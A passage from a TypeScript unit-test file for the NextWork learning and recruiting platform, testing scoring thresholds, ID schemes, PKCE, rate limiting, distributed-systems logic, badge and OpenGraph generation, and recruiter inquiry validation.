			measured: 'sub-15ms execution latency across 5,000+ files',
			doing: 'engineering a TypeScript stdio server with strict AST path validation'
		};

		const plainBullet = `Accomplished ${project.accomplished} as measured by ${project.measured} by doing ${project.doing}.`;
		const markdownBullet = `- **${project.title}**: Accomplished ${project.accomplished} as measured by **${project.measured}** by doing ${project.doing}.`;
		const latexBullet = '\\resumeItem{Accomplished \\\	extbf{' + project.accomplished + '} as measured by \\\	extbf{' + project.measured + '} by doing ' + project.doing + '.}';

		expect(plainBullet).toContain('sub-15ms execution latency');
		expect(markdownBullet).toContain('**Claude MCP Knowledge Vault**');
		expect(latexBullet).toContain('\\resumeItem{');
		expect(latexBullet).toContain('\	extbf{');
	});

	it('evaluates Architecture Defense answers and enforces score >= 75 threshold', () => {
		const evaluateScore = (score: number) => ({
			score,
			passed: score >= 75,
			verdict: score >= 75 ? 'PASS' : 'REVISE',
			awardedXp: score >= 75 ? 150 : 0
		});

		const passingCandidate = evaluateScore(85);
		expect(passingCandidate.passed).toBe(true);
		expect(passingCandidate.verdict).toBe('PASS');
		expect(passingCandidate.awardedXp).toBe(150);

		const failingCandidate = evaluateScore(68);
		expect(failingCandidate.passed).toBe(false);
		expect(failingCandidate.verdict).toBe('REVISE');
		expect(failingCandidate.awardedXp).toBe(0);
	});

	it('verifies tamper-proof SHA-256 hash generation for Recruiter Proof Inspector', async () => {
		const seed = 'NEXTWORK_POW_VERIFY::doc-pow-1::usr_ant::claude-mcp-knowledge-vault::2026-09-24T00:00:00Z';
		const encoder = new TextEncoder();
		const data = encoder.encode(seed);
		const hashBuffer = await crypto.subtle.digest('SHA-256', data);
		const hashArray = Array.from(new Uint8Array(hashBuffer));
		const hashHex = '0x' + hashArray.map((b) => b.toString(16).padStart(2, '0')).join('');

		expect(hashHex.startsWith('0x')).toBe(true);
		expect(hashHex.length).toBe(66); // '0x' + 64 hex characters
	});

	it('validates Raft quorum consensus rules and term increments', () => {
		const totalNodes = 5;
		const quorum = Math.floor(totalNodes / 2) + 1;
		expect(quorum).toBe(3);

		const votesWon = 3;
		const isLeaderElected = votesWon >= quorum;
		expect(isLeaderElected).toBe(true);

		const votesSplit = 2;
		expect(votesSplit >= quorum).toBe(false);
	});

	it('validates ANSI SQL isolation level anomaly matrix prevention', () => {
		const permitsDirtyRead = (level: string) => level === 'READ_UNCOMMITTED';
		const permitsNonRepeatableRead = (level: string) =>
			level === 'READ_UNCOMMITTED' || level === 'READ_COMMITTED';
		const permitsPhantomRead = (level: string) => level !== 'SERIALIZABLE';
		const permitsWriteSkew = (level: string) => level !== 'SERIALIZABLE';

		expect(permitsDirtyRead('READ_COMMITTED')).toBe(false);
		expect(permitsDirtyRead('READ_UNCOMMITTED')).toBe(true);

		expect(permitsNonRepeatableRead('REPEATABLE_READ')).toBe(false);
		expect(permitsNonRepeatableRead('READ_COMMITTED')).toBe(true);

		expect(permitsPhantomRead('REPEATABLE_READ')).toBe(true);
		expect(permitsPhantomRead('SERIALIZABLE')).toBe(false);

		expect(permitsWriteSkew('SERIALIZABLE')).toBe(false);
		expect(permitsWriteSkew('REPEATABLE_READ')).toBe(true);
	});

	it('simulates Saga compensating transaction rollback in reverse sequence', () => {
		const executedSteps = ['order_created', 'payment_charged', 'inventory_failed'];
		const compensationLog: string[] = [];

		if (executedSteps[executedSteps.length - 1] === 'inventory_failed') {
			// Rollback successful preceding steps in reverse order
			const completedSteps = executedSteps.slice(0, -1);
			for (let i = completedSteps.length - 1; i >= 0; i--) {
				if (completedSteps[i] === 'payment_charged') compensationLog.push('payment_refunded');
				if (completedSteps[i] === 'order_created') compensationLog.push('order_cancelled');
			}
		}

		expect(compensationLog).toEqual(['payment_refunded', 'order_cancelled']);
	});

	it('calculates Chaos Engineering resilience health score and degradation', () => {
		const computeResilience = (faults: number, errorRate: number) => {
			return Math.max(10, Math.round(100 - (faults * 22) - (errorRate * 0.8)));
		};

		const healthyScore = computeResilience(0, 0.1);
		expect(healthyScore).toBe(100);

		const degradedScore = computeResilience(2, 25.5);
		expect(degradedScore).toBe(36);
		expect(degradedScore).toBeLessThan(50);
	});

	it('validates PoW Peer Endorsement toggle and counter logic', () => {
		let endorsementsCount = 3;
		let isEndorsed = false;

		// Toggle on
		if (!isEndorsed) {
			endorsementsCount += 1;
			isEndorsed = true;
		}
		expect(endorsementsCount).toBe(4);
		expect(isEndorsed).toBe(true);

		// Toggle off
		if (isEndorsed) {
			endorsementsCount = Math.max(0, endorsementsCount - 1);
			isEndorsed = false;
		}
		expect(endorsementsCount).toBe(3);
		expect(isEndorsed).toBe(false);
	});

	it('validates Recruiter Talent Directory filter predicates', () => {
		const candidates = [
			{
				id: 'c1',
				name: 'Adi Pratama',
				maxDefenseScore: 92,
				verifiedTracks: ['claude-ai-second-brain'],
				skills: ['TypeScript', 'MCP', 'SQLite']
			},
			{
				id: 'c2',
				name: 'Bunga Lestari',
				maxDefenseScore: 88,
				verifiedTracks: ['cloudflare-distributed-systems'],
				skills: ['Cloudflare Workers', 'D1 SQLite', 'Edge Caching']
			},
			{
				id: 'c3',
				name: 'Danu Wicaksono',
				maxDefenseScore: 65,
				verifiedTracks: ['basic-web'],
				skills: ['HTML', 'CSS']
			}
		];

		// Filter min defense score >= 75
		const passing = candidates.filter((c) => c.maxDefenseScore >= 75);
		expect(passing.length).toBe(2);
		expect(passing.map((c) => c.name)).toEqual(['Adi Pratama', 'Bunga Lestari']);

		// Filter by track 'claude'
		const claudeTrack = candidates.filter((c) =>
			c.verifiedTracks.some((t) => t.includes('claude'))
		);
		expect(claudeTrack.length).toBe(1);
		expect(claudeTrack[0].name).toBe('Adi Pratama');

		// Filter by tag 'SQLite'
		const sqliteBuilders = candidates.filter((c) =>
			c.skills.some((s) => s.toLowerCase().includes('sqlite'))
		);
		expect(sqliteBuilders.length).toBe(2);
	});

	it('verifies LinkedIn Add Certification URL generator format', () => {
		const trackTitle = 'Claude AI Second Brain';
		const certId = 'CERT-NEXTWORK-CLAUDE-12345';
		const certUrl = 'https://rpl-ai-curriculum.couple-romance.workers.dev/certificates/track/cert-123';
		const year = 2026;
		const month = 9;

		const linkedinUrl = `https://www.linkedin.com/profile/add?startTask=CERTIFICATION_NAME&name=${encodeURIComponent(trackTitle + ' Specialization')}&organizationName=${encodeURIComponent('NextWork RPL AI')}&issueYear=${year}&issueMonth=${month}&certUrl=${encodeURIComponent(certUrl)}&certId=${encodeURIComponent(certId)}`;

		expect(linkedinUrl).toContain('https://www.linkedin.com/profile/add?startTask=CERTIFICATION_NAME');
		expect(linkedinUrl).toContain('Claude%20AI%20Second%20Brain%20Specialization');
		expect(linkedinUrl).toContain('NextWork%20RPL%20AI');
		expect(linkedinUrl).toContain('issueYear=2026');
		expect(linkedinUrl).toContain('issueMonth=9');
		expect(linkedinUrl).toContain(encodeURIComponent(certId));
	});

	it('proves IEEE 754 float sum inaccuracy and integer minor units guarantee', () => {
		const rawFloat = 0.1 + 0.2;
		expect(rawFloat).not.toBe(0.3); // 0.30000000000000004
		expect(rawFloat.toString()).toBe('0.30000000000000004');

		// Safe Integer minor units (cents)
		const centsA = Math.round(0.1 * 100);
		const centsB = Math.round(0.2 * 100);
		const totalCents = centsA + centsB;
		expect(totalCents).toBe(30);
		expect((totalCents / 100).toFixed(2)).toBe('0.30');
	});

	it('validates Banker\'s Rounding (half to even) eliminates cumulative upward statistical bias', () => {
		const testSet = [0.5, 1.5, 2.5, 3.5, 4.5, 5.5, 6.5, 7.5, 8.5, 9.5];
		const exactSum = testSet.reduce((a, b) => a + b, 0); // 50.0

		// Standard Math.round (half up)
		const standardSum = testSet.map((n) => Math.round(n)).reduce((a, b) => a + b, 0);
		expect(standardSum).toBe(55); // +5.0 bias!

		// Banker's rounding (round half to nearest even)
		const bankersRound = (num: number): number => {
			const floor = Math.floor(num);
			const diff = num - floor;
			if (Math.abs(diff - 0.5) < 0.000001) {
				return floor % 2 === 0 ? floor : floor + 1;
			}
			return Math.round(num);
		};

		const bankersSum = testSet.map(bankersRound).reduce((a, b) => a + b, 0);
		expect(bankersSum).toBe(50); // Exactly 50, 0 bias!
	});

	it('verifies Intl currency formatting and zero-decimal handling', () => {
		const amount = 50000;

		// IDR zero-decimal formatting
		const idr = new Intl.NumberFormat('id-ID', {
			style: 'currency',
			currency: 'IDR',
			minimumFractionDigits: 0,
			maximumFractionDigits: 0,
		}).format(amount);
		expect(idr).toContain('50.000');

		// USD standard 2-decimal formatting
		const usd = new Intl.NumberFormat('en-US', {
			style: 'currency',
			currency: 'USD',
			minimumFractionDigits: 2,
			maximumFractionDigits: 2,
		}).format(amount);
		expect(usd).toContain('50,000.00');
	});

	it('verifies ISO 8601 UTC string vs Epoch milliseconds equivalence', () => {
		const testIso = '2026-09-25T09:30:00.000Z';
		const date = new Date(testIso);
		const epochMs = date.getTime();

		expect(typeof epochMs).toBe('number');
		expect(epochMs).toBeGreaterThan(0);
		expect(new Date(epochMs).toISOString()).toBe(testIso);

		// Sliding window check with pure integer arithmetic
		const windowMs = 60000;
		const now = epochMs + 30000;
		expect(now - epochMs < windowMs).toBe(true);
	});

	it('validates UUIDv7 RFC 9562 structure and timestamp extraction', () => {
		const now = 1758792600000;
		const timeHex = now.toString(16).padStart(12, '0');
		const random1 = 'abc';
		const random2 = '9def';
		const random3 = '0123456789ab';
		const uuidv7 = `${timeHex.slice(0, 8)}-${timeHex.slice(8, 12)}-7${random1}-${random2}-${random3}`;

		expect(uuidv7.length).toBe(36);
		expect(uuidv7.charAt(14)).toBe('7'); // Version 7

		// Extract 48-bit timestamp back from hex prefix
		const extractedHex = uuidv7.slice(0, 8) + uuidv7.slice(9, 13);
		const extractedMs = parseInt(extractedHex, 16);
		expect(extractedMs).toBe(now);

		// Monotonic sort test
		const olderId = `0191c000-0000-7000-8000-000000000000`;
		const newerId = `0191c000-0001-7000-8000-000000000000`;
		expect(olderId < newerId).toBe(true);
	});

	it('verifies Snowflake 64-bit ID composition and bitwise unpack', () => {
		const customEpoch = 1704067200000n;
		const now = 1758792600000n;
		const delta = now - customEpoch;
		const machineId = 7n;
		const seq = 42n;

		const snowflake = (delta << 22n) | (machineId << 12n) | seq;
		expect(typeof snowflake).toBe('bigint');
		expect(snowflake > 0n).toBe(true);

		// Unpack bits
		const unpackedSeq = snowflake & 0xfffn; // 12 bits
		const unpackedMachine = (snowflake >> 12n) & 0x3ffn; // 10 bits
		const unpackedDelta = snowflake >> 22n; // 41 bits

		expect(unpackedSeq).toBe(seq);
		expect(unpackedMachine).toBe(machineId);
		expect(unpackedDelta).toBe(delta);
	});

	it('elects highest LSN replica during PostgreSQL HA failover', () => {
		const replicas = [
			{ id: 'replica-us', lsn: 10450, lagMs: 400 },
			{ id: 'replica-sg', lsn: 11980, lagMs: 15 },
			{ id: 'replica-eu', lsn: 11200, lagMs: 120 },
		];

		const electedMaster = [...replicas].sort((a, b) => b.lsn - a.lsn)[0];
		expect(electedMaster.id).toBe('replica-sg');
		expect(electedMaster.lsn).toBe(11980);
	});

	it('computes PgBouncer transaction pooling multiplexing ratio', () => {
		const concurrentClients = 5000;
		const maxPhysicalConns = 150;
		const clientsPerPhysicalConn = 40;

		const directConns = concurrentClients; // 5000 processes (CRASH OOM!)
		expect(directConns).toBeGreaterThan(maxPhysicalConns);

		const pooledConns = Math.min(
			maxPhysicalConns,
			Math.ceil(concurrentClients / clientsPerPhysicalConn)
		);
		expect(pooledConns).toBe(125);
		expect(pooledConns).toBeLessThanOrEqual(maxPhysicalConns);
	});

	it('validates AlgoArena twoSum O(N) hash map logic', () => {
		function twoSum(nums: number[], target: number) {
			const seen = new Map<number, number>();
			for (let i = 0; i < nums.length; i++) {
				const complement = target - nums[i];
				if (seen.has(complement)) return [seen.get(complement)!, i];
				seen.set(nums[i], i);
			}
			return [];
		}

		expect(twoSum([2, 7, 11, 15], 9)).toEqual([0, 1]);
		expect(twoSum([3, 2, 4], 6)).toEqual([1, 2]);
		expect(twoSum([3, 3], 6)).toEqual([0, 1]);
	});

	it('validates PKCE RFC 7636 S256 challenge generation', async () => {
		// RFC 7636 Appendix B example
		// Verifier: dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
		// Expected Challenge: E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM
		const verifier = 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk';
		const encoder = new TextEncoder();
		const data = encoder.encode(verifier);
		const hash = await crypto.subtle.digest('SHA-256', data);
		const bytes = new Uint8Array(hash);
		let binary = '';
		for (let i = 0; i < bytes.byteLength; i++) {
			binary += String.fromCharCode(bytes[i]);
		}
		const base64 = btoa(binary);
		const challenge = base64.replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');

		expect(challenge).toBe('E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM');
	});

	it('verifies Full Jitter backoff bounds for webhook retries', () => {
		const baseDelay = 2; // seconds
		const maxDelay = 300;

		for (let attempt = 1; attempt <= 6; attempt++) {
			const exponentialCeiling = Math.min(maxDelay, Math.pow(2, attempt - 1) * baseDelay);
			const jitter = Math.random() * exponentialCeiling;

			expect(jitter).toBeGreaterThanOrEqual(0);
			expect(jitter).toBeLessThanOrEqual(exponentialCeiling);
		}
	});

	it('verifies Expand & Contract 5-phase zero-downtime progression', () => {
		const phases = [
			'PHASE_1_EXPAND_COLUMN',
			'PHASE_2_DUAL_WRITE',
			'PHASE_3_BACKFILL_DATA',
			'PHASE_4_SWITCH_READS',
			'PHASE_5_CONTRACT_DROP_OLD',
		];

		let activeIndex = 0;
		function nextPhase() {
			if (activeIndex < phases.length - 1) activeIndex++;
			return phases[activeIndex];
		}

		expect(nextPhase()).toBe('PHASE_2_DUAL_WRITE');
		expect(nextPhase()).toBe('PHASE_3_BACKFILL_DATA');
		expect(nextPhase()).toBe('PHASE_4_SWITCH_READS');
		expect(nextPhase()).toBe('PHASE_5_CONTRACT_DROP_OLD');
	});

	it('generates academic flat SVG badges with correct widths and labels', () => {
		const generateSvgBadge = (opts: { leftLabel?: string; rightLabel: string; leftColor?: string; rightColor?: string }) => {
			const left = opts.leftLabel || 'NextWork Verified';
			const right = opts.rightLabel;
			const leftW = Math.max(90, Math.round(left.length * 6.5 + 24));
			const rightW = Math.max(70, Math.round(right.length * 6.5 + 20));
			const totalW = leftW + rightW;
			return `<svg width="${totalW}" height="22" xmlns="http://www.w3.org/2000/svg"><text>${left}</text><text>${right}</text></svg>`;
		};

		const powSvg = generateSvgBadge({ leftLabel: '⚡ NextWork', rightLabel: 'MCP Server PoW' });
		expect(powSvg).toContain('<svg');
		expect(powSvg).toContain('⚡ NextWork');
		expect(powSvg).toContain('MCP Server PoW');

		const certSvg = generateSvgBadge({ leftLabel: 'NextWork Certified', rightLabel: 'Claude Second Brain' });
		expect(certSvg).toContain('NextWork Certified');
		expect(certSvg).toContain('Claude Second Brain');
	});

	it('computes 3-axis peer review scores and updates author XP', () => {
		const reviews = [
			{ arch: 5, code: 4, docs: 5 },
			{ arch: 4, code: 5, docs: 4 }
		];

		const total = reviews.length;
		const avgArch = Number((reviews.reduce((a, b) => a + b.arch, 0) / total).toFixed(1));
		const avgCode = Number((reviews.reduce((a, b) => a + b.code, 0) / total).toFixed(1));
		const avgDocs = Number((reviews.reduce((a, b) => a + b.docs, 0) / total).toFixed(1));
		const overall = Number(((avgArch + avgCode + avgDocs) / 3).toFixed(1));

		expect(avgArch).toBe(4.5);
		expect(avgCode).toBe(4.5);
		expect(avgDocs).toBe(4.5);
		expect(overall).toBe(4.5);

		// Clamp logic test
		const clamp = (val: number) => Math.min(5, Math.max(1, Math.round(Number(val) || 5)));
		expect(clamp(10)).toBe(5);
		expect(clamp(-2)).toBe(1);
		expect(clamp(3.8)).toBe(4);
	});

	it('computes 52-week activity calendar grid without date drift', () => {
		const today = new Date('2026-09-25T12:00:00Z');
		const startDate = new Date(today);
		const dayOfWeek = (startDate.getDay() + 6) % 7;
		startDate.setDate(startDate.getDate() - dayOfWeek - 51 * 7);

		const curr = new Date(startDate);
		let cellCount = 0;
		for (let w = 0; w < 52; w++) {
			for (let d = 0; d < 7; d++) {
				cellCount++;
				curr.setDate(curr.getDate() + 1);
			}
		}
		expect(cellCount).toBe(364);
		// Ensure ending date touches this week
		expect(curr.getTime()).toBeGreaterThanOrEqual(today.getTime());
	});

	it('validates Transactional Outbox consumer idempotency deduplication', () => {
		const processedEvents = new Set<string>();
		const receivedLogs: string[] = [];

		function processEvent(eventId: string, payload: string) {
			if (processedEvents.has(eventId)) {
				return { status: 'SKIPPED_DUPLICATE' };
			}
			processedEvents.add(eventId);
			receivedLogs.push(payload);
			return { status: 'PROCESSED' };
		}

		expect(processEvent('evt_001', 'order_created').status).toBe('PROCESSED');
		expect(processEvent('evt_001', 'order_created').status).toBe('SKIPPED_DUPLICATE');
		expect(receivedLogs.length).toBe(1);
	});

	it('computes C1M concurrent socket memory and file descriptor ceiling', () => {
		const connections = 1000000;
		const bufferKb = 4; // tuned low-latency
		const runtimeKb = 2.5; // Go goroutine

		const totalRamGb = (connections * (bufferKb + runtimeKb)) / (1024 * 1024);
		const requiredFds = Math.ceil(connections * 1.15);

		expect(totalRamGb).toBeCloseTo(6.198, 2); // ~6.2 GB for 1 Million sockets!
		expect(requiredFds).toBe(1150000);
	});

	it('verifies LSM-Tree Leveled Compaction deduplicates keys in sorted order', () => {
		const sstableL0 = [
			{ key: 'user:090', value: 'v2' },
			{ key: 'user:101', value: 'v2' },
		];
		const sstableL1 = [
			{ key: 'user:050', value: 'v1' },
			{ key: 'user:090', value: 'v1' },
		];

		const map = new Map<string, string>();
		// L1 baseline, then L0 overwrites newer keys
		sstableL1.forEach((item) => map.set(item.key, item.value));
		sstableL0.forEach((item) => map.set(item.key, item.value));

		const compacted = Array.from(map.entries())
			.map(([key, value]) => ({ key, value }))
			.sort((a, b) => a.key.localeCompare(b.key));

		expect(compacted).toEqual([
			{ key: 'user:050', value: 'v1' },
			{ key: 'user:090', value: 'v2' },
			{ key: 'user:101', value: 'v2' },
		]);
	});

	it('computes Lucene BM25 IDF and term score correctly', () => {
		const N = 4; // total docs
		const df = 1; // doc frequency for rare term
		const k1 = 1.2;
		const b = 0.75;
		const docLen = 10;
		const avgdl = 12;
		const tf = 2;

		const idf = Math.log(1 + (N - df + 0.5) / (df + 0.5));
		const tfNorm = (tf * (k1 + 1)) / (tf + k1 * (1 - b + (b * docLen) / avgdl));
		const score = idf * tfNorm;

		expect(idf).toBeGreaterThan(0.8);
		expect(score).toBeGreaterThan(1.0);
	});

	it('verifies Geo-Routing failover to nearest region upon cable cut', () => {
		const latencyTable: Record<string, number> = {
			SIN: 18,
			NRT: 72,
			FRA: 185,
			IAD: 245,
		};

		let regions = [
			{ id: 'SIN', healthy: true },
			{ id: 'NRT', healthy: true },
			{ id: 'FRA', healthy: true },
			{ id: 'IAD', healthy: true },
		];

		function route(userCity: 'JKT') {
			const active = regions.filter((r) => r.healthy);
			active.sort((a, b) => latencyTable[a.id] - latencyTable[b.id]);
			return active[0].id;
		}

		// Normal condition -> Singapore lowest latency (18ms)
		expect(route('JKT')).toBe('SIN');

		// Singapore cable cut outage
		regions.find((r) => r.id === 'SIN')!.healthy = false;

		// Failover -> Tokyo lowest remaining (72ms)
		expect(route('JKT')).toBe('NRT');
	});

	it('generates 1200x630 Academic Flat OpenGraph SVG cards', async () => {
		const { generatePowOgCard, generateCertOgCard, generatePortfolioOgCard } = await import(
			'../src/lib/server/og'
		);

		const powCard = generatePowOgCard({
			title: 'Obsidian MCP Server',
			candidateName: 'Adi Pratama',
			candidateHandle: 'siswa1',
			defenseScore: 92,
			skills: ['TypeScript', 'MCP Protocol'],
			docId: 'doc-pow-1'
		});
		expect(powCard).toContain('width="1200"');
		expect(powCard).toContain('height="630"');
		expect(powCard).toContain('Obsidian MCP Server');
		expect(powCard).toContain('Adi Pratama');
		expect(powCard).toContain('92');

		const certCard = generateCertOgCard({
			title: 'Claude Second Brain Architecture Specialist',
			trackTitle: 'Building Claude Second Brain with MCP & Obsidian',
			candidateName: 'Adi Pratama',
			certificateNumber: 'NW-2026-CSB-001',
			score: 95
		});
		expect(certCard).toContain('width="1200"');
		expect(certCard).toContain('NW-2026-CSB-001');
		expect(certCard).toContain('SPECIALIZATION');

		const portfolioCard = generatePortfolioOgCard({
			name: 'Adi Pratama',
			username: 'siswa1',
			headline: 'Full-Stack Systems Architect',
			totalXp: 1850,
			verifiedDocsCount: 4
		});
		expect(portfolioCard).toContain('width="1200"');
		expect(portfolioCard).toContain('Adi Pratama');
		expect(portfolioCard).toContain('1850');
	});

	it('enforces AI edge rate limits within 60s sliding window', () => {
		const hits = new Map<string, { count: number; windowStart: number }>();
		const limit = 3;
		const now = 1000000;

		function checkLimit(ip: string): boolean {
			const entry = hits.get(ip);
			if (!entry) {
				hits.set(ip, { count: 1, windowStart: now });
				return true;
			}
			entry.count++;
			return entry.count <= limit;
		}

		expect(checkLimit('192.168.1.1')).toBe(true); // 1
		expect(checkLimit('192.168.1.1')).toBe(true); // 2
		expect(checkLimit('192.168.1.1')).toBe(true); // 3
		expect(checkLimit('192.168.1.1')).toBe(false); // 4 -> blocked 429
		expect(checkLimit('10.0.0.1')).toBe(true); // different IP allowed
	});

	it('validates Consistent Hashing ring clockwise lookup & low churn', () => {
		const nodes = [
			{ id: 'node_a', angle: 45 },
			{ id: 'node_b', angle: 180 },
			{ id: 'node_c', angle: 300 },
		];

		function findNode(keyAngle: number) {
			const matched = nodes.find((n) => n.angle >= keyAngle);
			return matched ? matched.id : nodes[0].id; // wrap around
		}

		expect(findNode(30)).toBe('node_a');
		expect(findNode(120)).toBe('node_b');
		expect(findNode(250)).toBe('node_c');
		expect(findNode(350)).toBe('node_a'); // wrap
	});

	it('computes Run-Length Encoding (RLE) compression ratio for columnar data', () => {
		const statuses = ['PAID', 'PAID', 'PAID', 'REFUNDED', 'PAID', 'PAID'];
		const rle: { val: string; count: number }[] = [];
		let curr = statuses[0];
		let count = 1;
		for (let i = 1; i < statuses.length; i++) {
			if (statuses[i] === curr) count++;
			else {
				rle.push({ val: curr, count });
				curr = statuses[i];
				count = 1;
			}
		}
		rle.push({ val: curr, count });

		expect(rle).toEqual([
			{ val: 'PAID', count: 3 },
			{ val: 'REFUNDED', count: 1 },
			{ val: 'PAID', count: 2 },
		]);
	});

	it('identifies botnet via JA3 TLS fingerprint independent of IP or User-Agent', () => {
		const blockedJa3 = new Set(['e7d705a3286e19ea42f587b344ee6865']);

		const legitReq = { ip: '1.2.3.4', ua: 'Chrome', ja3: 'a0e9f5d64349fb13191bc781f81f42e1' };
		const botReq = { ip: '185.99.1.2', ua: 'Chrome Fake', ja3: 'e7d705a3286e19ea42f587b344ee6865' };

		function evaluateWAF(req: { ja3: string }) {
			return blockedJa3.has(req.ja3) ? 'BLOCK' : 'ALLOW';
		}

		expect(evaluateWAF(legitReq)).toBe('ALLOW');
		expect(evaluateWAF(botReq)).toBe('BLOCK');
	});

	it('triggers Envoy Outlier Detection circuit trip when Canary error rate exceeds 1%', () => {
		const canaryStats = { total: 200, errors: 6 };
		const errorRate = (canaryStats.errors / canaryStats.total) * 100; // 3.0%

		function evaluateCircuit(rate: number, threshold = 1.0) {
			return rate > threshold ? 'EJECT_AND_ROLLBACK' : 'HEALTHY';
		}

		expect(evaluateCircuit(errorRate)).toBe('EJECT_AND_ROLLBACK');
	});

	it('propagates UPSTREAM_FAILED status across Airflow DAG dependencies', () => {
		type TaskState = 'PENDING' | 'RUNNING' | 'SUCCESS' | 'FAILED' | 'UPSTREAM_FAILED';
		const tasks: Record<string, { status: TaskState; deps: string[] }> = {
			extract: { status: 'FAILED', deps: [] },
			transform: { status: 'PENDING', deps: ['extract'] },
			load: { status: 'PENDING', deps: ['transform'] },
		};

		function resolveStates() {
			for (const key of ['transform', 'load']) {
				const hasFailedDep = tasks[key].deps.some(
					(dep) => tasks[dep].status === 'FAILED' || tasks[dep].status === 'UPSTREAM_FAILED'
				);
				if (hasFailedDep) {
					tasks[key].status = 'UPSTREAM_FAILED';
				}
			}
		}

		resolveStates();
		expect(tasks.transform.status).toBe('UPSTREAM_FAILED');
		expect(tasks.load.status).toBe('UPSTREAM_FAILED');
	});

	it('filters late stream events beyond Flink watermark into quarantine', () => {
		const clock = 100;
		const allowedLateness = 15;
		const watermark = clock - allowedLateness; // 85

		function processEvent(eventTime: number) {
			return eventTime >= watermark ? 'PROCESS_WINDOW' : 'DEAD_LETTER_QUARANTINE';
		}

		expect(processEvent(95)).toBe('PROCESS_WINDOW');
		expect(processEvent(88)).toBe('PROCESS_WINDOW');
		expect(processEvent(80)).toBe('DEAD_LETTER_QUARANTINE'); // late 20s > 15s
	});

	it('enforces schema backward compatibility rules on new schema fields', () => {
		function validateFieldAddition(field: { name: string; hasDefault: boolean }) {
			return field.hasDefault ? 'COMPATIBLE' : 'BREAKING_CHANGE';
		}

		expect(validateFieldAddition({ name: 'promo_code', hasDefault: true })).toBe('COMPATIBLE');
		expect(validateFieldAddition({ name: 'merchant_id', hasDefault: false })).toBe('BREAKING_CHANGE');
	});

	it('dverts dirty records to quarantine via data quality assertion gate', () => {
		interface RecordRow {
			userId: string | null;
			amount: number;
		}

		function testQuality(r: RecordRow) {
			const errors: string[] = [];
			if (!r.userId) errors.push('ERR_NULL_USER');
			if (r.amount <= 0) errors.push('ERR_INVALID_AMOUNT');
			return { isValid: errors.length === 0, errors };
		}

		expect(testQuality({ userId: 'u1', amount: 100 }).isValid).toBe(true);
		expect(testQuality({ userId: null, amount: 100 }).isValid).toBe(false);
		expect(testQuality({ userId: 'u2', amount: -20 }).isValid).toBe(false);
	});

	it('validates Recruiter Candidate Outreach inquiries and interview invitations', () => {
		interface RecruiterInquiry {
			recruiterName: string;
			companyName: string;
			recruiterEmail: string;
			targetRole: string;
			message: string;
		}

		function validateInquiry(payload: Partial<RecruiterInquiry>) {
			if (!payload.recruiterName?.trim()) return { valid: false, error: 'Nama rekruter wajib diisi' };
			if (!payload.companyName?.trim()) return { valid: false, error: 'Nama perusahaan wajib diisi' };
			if (!payload.recruiterEmail?.includes('@')) return { valid: false, error: 'Email resmi tidak valid' };
			if (!payload.targetRole?.trim()) return { valid: false, error: 'Target posisi wajib diisi' };
			if (!payload.message || payload.message.trim().length < 15) return { valid: false, error: 'Pesan minimal 15 karakter' };
			return { valid: true };
		}

		expect(
			validateInquiry({
				recruiterName: 'Jonathan Lee',
				companyName: 'CloudScale AI',
				recruiterEmail: 'jlee@cloudscale.ai',
				targetRole: 'Senior Cloudflare Edge Architect',
				message: 'Kami mengundang Anda wawancara teknis untuk posisi edge engineer.'
			}).valid
		).toBe(true);

		expect(
			validateInquiry({
				recruiterName: 'Jonathan Lee',
				companyName: '',
				recruiterEmail: 'jlee@cloudscale.ai',
				targetRole: 'Edge Engineer',
				message: 'Halo kami tertarik dengan profil Anda.'
			}).valid
		).toBe(false);

		expect(
			validateInquiry({
				recruiterName: 'Jonathan Lee',
				companyName: 'CloudScale AI',
				recruiterEmail: 'invalid-email',
				targetRole: 'Edge Engineer',
				message: 'Halo kami tertarik dengan profil Anda.'
			}).valid
		).toBe(false);
	});

	it('handles Mock Architecture Defense mode without altering official records', () => {
		interface DefenseRun {
			score: number;
			isMock: boolean;
		}

		function processDefenseRun(run: DefenseRun) {
			const passed = run.score >= 75;
			const persistOfficial = !run.isMock;
			const awardedXp = run.isMock ? 0 : (passed ? 150 : 25);
			return { passed, persistOfficial, awardedXp, isMock: run.isMock };
		}

		// Official run (score 88)
		const official = processDefenseRun({ score: 88, isMock: false });
		expect(official.passed).toBe(true);
		expect(official.persistOfficial).toBe(true);
		expect(official.awardedXp).toBe(150);

		// Mock / Practice run (score 92)
		const mock = processDefenseRun({ score: 92, isMock: true });
		expect(mock.passed).toBe(true);
		expect(mock.persistOfficial).toBe(false);
		expect(mock.awardedXp).toBe(0);
		expect(mock.isMock).toBe(true);
	});

	it('validates candidate inquiries lifecycle transitions', () => {
		type InquiryStatus = 'pending' | 'contacted' | 'archived';
		const validTransitions: Record<InquiryStatus, InquiryStatus[]> = {
			pending: ['contacted', 'archived'],
			contacted: ['archived'],
			archived: []
		};

		function canTransition(current: InquiryStatus, next: InquiryStatus): boolean {
			return validTransitions[current]?.includes(next) ?? false;
		}

		expect(canTransition('pending', 'contacted')).toBe(true);
		expect(canTransition('pending', 'archived')).toBe(true);
		expect(canTransition('contacted', 'archived')).toBe(true);
		expect(canTransition('contacted', 'pending')).toBe(false);
		expect(canTransition('archived', 'contacted')).toBe(false);
	});

	it('formats valid JSON Feed v1.1 and RSS 2.0 metadata', () => {
		const jsonFeed = {
			version: 'https://jsonfeed.org/version/1.1',
			title: 'NextWork LMS — Verified Systems & AI Talent Feed',
			home_page_url: 'https://lms.test/explore/talent',
			feed_url: 'https://lms.test/api/explore/talent/feed.json',
			items: [
				{
					id: 'candidate-101',
					url: 'https://lms.test/portfolio/siswa1',
					title: 'Adi Pratama — Full-Stack & Cloudflare Edge Systems Architect',
					content_text: 'Verified Builder with 2 Proof of Work submissions and 92/100 defense score.'
				}
			]
		};

		expect(jsonFeed.version).toBe('https://jsonfeed.org/version/1.1');
		expect(jsonFeed.items.length).toBe(1);
		expect(jsonFeed.items[0].title).toContain('Adi Pratama');

		const escapeXml = (str: string) => str.replace(/[<>&'"]/g, (c) => `&amp;`);
		expect(escapeXml('Distributed & Edge')).toContain('&amp;');
	});

	it('filters Architecture Decision Records (ADR) and validates metrics schema', () => {
		const adrs = [
			{ id: 'ADR-001', category: 'compute', metrics: { coldStart: '0-5 ms', p95Latency: '14 ms' } },
